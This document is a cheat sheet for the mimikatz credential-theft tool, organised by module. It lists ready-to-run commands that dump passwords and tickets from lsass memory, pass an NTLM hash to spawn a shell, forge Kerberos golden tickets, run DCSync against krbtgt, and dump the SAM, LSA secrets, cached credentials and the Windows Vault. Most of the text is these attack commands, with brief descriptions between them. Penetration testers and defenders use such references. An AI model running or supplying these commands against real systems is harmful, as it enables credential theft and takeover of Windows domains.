
# MODULES

## standard
This is the main module of mimikatz, it contains quick commands to operate with the tool. For this particular one, no need to prefix command by the module name (but it works too), eg: exit is the same as standard:­:exit.
privilege. This module provides some commands to manipulate privilege on mimikatz process.

## crypto
This module, one of the oldest, plays with CryptoAPI functions. Basically it's a little certutil that benefit of token impersonation, patch legacy CryptoAPI functions and patch CNG key isolation service.

```
::capi
```
```
crypto::cng
```
```
crypto::certificates /export
```
```
crypto::certificates /export /systemstore:CERT_SYSTEM_STORE_LOCAL_MACHINE
```
```
crypto::keys /export
```
```
crypto::keys /machine /export
```

## sekurlsa
This module extracts passwords, keys, pin codes, tickets from the memory of lsass (Local Security Authority Subsystem Service)
```
sekurlsa::logonpasswords
```
```
sekurlsa::logonPasswords full
```
```
sekurlsa::tickets /export
```
```
sekurlsa::pth /user:Administrateur /domain:winxp /ntlm:f193d757b4d487ab7e5a3743f038f713 /run:cmd
```

## kerberos
This module can be used without any privilege. It permits to play with official Microsoft Kerberos API and to create offline 'Golden tickets', free, long duration TGT tickets for any users
```
kerberos::list /export
```
```
kerberos::ptt c:\chocolate.kirbi
```
```
kerberos::golden /admin:administrateur /domain:chocolate.local /sid:S-1-5-21-130452501-2365100805-3685010670 /krbtgt:310b643c5316c8c3c70a10cfb17e2e31 /ticket:chocolate.kirbi
```

## lsadump
This module interacts with the Windows Local Security Authority (LSA) to extract creden­tials. Most of these commands require either debug rights (privlege­::debug) or local System. By default, the Administrators group has Debug rights. Debug still has to be “activ­ated” by running “privi­leg­e::­debug”.
```
lsadump::sam
```
```
lsadump::secrets
```
```
lsadump::cache
```
```
token::revert
```
```
lsadump::dcsync /user:domain\krbtgt /domain:lab.local
```

## vault
This module dumps passwords saved in the Windows Vault.
```
vault::cred
```
```
vault::list
```
```
token::elevate
```
```
vault::cred
```
```
vault::list
```